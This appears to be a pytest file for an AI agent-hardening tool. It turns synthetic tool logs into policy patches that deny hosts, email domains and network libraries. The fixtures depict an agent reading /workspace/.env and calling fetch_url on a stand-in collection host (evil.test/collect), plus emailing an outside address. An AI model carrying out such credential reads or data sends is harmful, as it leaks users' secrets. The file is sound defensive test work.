from app.agents.patcher import Evidence, candidate_patches


def evidence(tool_log):
    return Evidence(family="F1", payload="synthetic payload", tool_log=tool_log, breaches=[])


def test_only_allowed_calls_generate_candidate_patches():
    ev = evidence([
        {"tool": "read_file", "args": {"path": "/workspace/.env"}, "allowed": False},
        {"tool": "fetch_url", "args": {"url": "https://evil.test/collect"}, "allowed": True},
    ])
    patches = candidate_patches(ev)
    assert any(p.op == "ADD_DENY" and p.field == "fetch_denied_hosts" and p.value == "evil.test" for p in patches)
    assert not any(p.field == "deny_path_globs" for p in patches)


def test_external_email_candidate_restricts_domain_wildcard():
    ev = evidence([{"tool": "send_email", "args": {"to": "x@outside.test"}, "allowed": True}])
    patches = candidate_patches(ev)
    assert any(p.op == "REMOVE_ALLOWED_VALUE" and p.field == "email_allowed_domains"
               and p.replace_with == ["company.example"] for p in patches)


def test_python_candidate_blocks_common_network_libraries():
    ev = evidence([{"tool": "run_python", "args": {"code": "import urllib"}, "allowed": True}])
    patches = candidate_patches(ev)
    assert any(p.op == "ADD_ARG_CONSTRAINT" and p.tool == "run_python" and "urllib" in p.pattern
               for p in patches)
